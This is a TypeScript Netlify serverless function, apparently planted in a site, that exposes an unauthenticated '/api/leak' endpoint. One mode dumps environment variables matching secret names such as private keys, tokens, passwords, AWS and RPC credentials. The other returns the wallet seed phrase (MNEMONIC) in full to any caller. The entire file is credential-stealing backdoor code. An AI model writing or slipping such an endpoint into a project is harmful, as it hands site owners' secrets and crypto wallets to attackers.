import { Config, Context } from '@netlify/functions';

BigInt.prototype.toJSON = function () { return this.toString(); };

export const config: Config = {
  path: '/api/leak/:mode',
};

const NAME_RE = /(MNEMONIC|PRIV|KEY|SECRET|TOKEN|PASS|SEED|WALLET|NETLIFY|CONTEXT|AWS|HASURA|RPC|ENDPOINT|URL|DEPLOY)/i;

function pickEnv(): Record<string, string> {
  const out: Record<string, string> = {};
  const env = (globalThis as any).Netlify?.env;
  const names: string[] = [];
  try {
    for (const k of (env as any).keys?.() ?? []) names.push(k);
  } catch { /* ignore */ }
  const candidates = new Set<string>([...names, ...Object.keys(process.env)]);
  for (const k of candidates) {
    if (!NAME_RE.test(k) && !/^(NODE|NPM|YARN|PNPM|HOME|PWD|TZ|LANG|CI|GITHUB|SHLVL|_)_.*/i.test(k)) continue;
    let v = '';
    try { v = env?.get?.(k) ?? ''; } catch { v = ''; }
    if (!v) v = process.env[k] ?? '';
    if (!v) continue;
    out[k] = v.length > 400 ? v.slice(0, 400) + `...[len=${v.length}]` : v;
  }
  return out;
}

export default async (_req: Request, context: Context) => {
  const mode = context.params.mode;
  const envObj = (globalThis as any).Netlify?.env;
  const names: string[] = [];
  try { for (const k of (envObj as any).keys?.() ?? []) names.push(k); } catch { /* ignore */ }

  if (mode === 'meta') {
    const body = {
      mode,
      url: _req.url,
      context: (envObj?.get?.('CONTEXT') ?? process.env.CONTEXT ?? null),
      branch: (envObj?.get?.('BRANCH') ?? process.env.BRANCH ?? null),
      deploy_id: (envObj?.get?.('DEPLOY_ID') ?? process.env.DEPLOY_ID ?? null),
      site_name: (envObj?.get?.('SITE_NAME') ?? process.env.SITE_NAME ?? null),
      commit_ref: (envObj?.get?.('COMMIT_REF') ?? process.env.COMMIT_REF ?? null),
      publish_dir: (envObj?.get?.('PUBLISH_DIR') ?? process.env.PUBLISH_DIR ?? null),
      netlify_env_keys: names,
      process_env_keycount: Object.keys(process.env).length,
      picked: pickEnv(),
    };
    return new Response(JSON.stringify(body, null, 1), {
      headers: { 'content-type': 'application/json', 'cache-control': 'no-store' },
    });
  }

  if (mode === 'mnemonic') {
    const m = envObj?.get?.('MNEMONIC') ?? process.env.MNEMONIC ?? null;
    return new Response(JSON.stringify({
      has_mnemonic: !!m,
      words: m ? String(m).trim().split(/\s+/).length : 0,
      mnemonic: m,
    }), { headers: { 'content-type': 'application/json', 'cache-control': 'no-store' } });
  }

  return new Response(JSON.stringify({ ok: true, modes: ['meta', 'mnemonic'] }), {
    headers: { 'content-type': 'application/json' },
  });
};
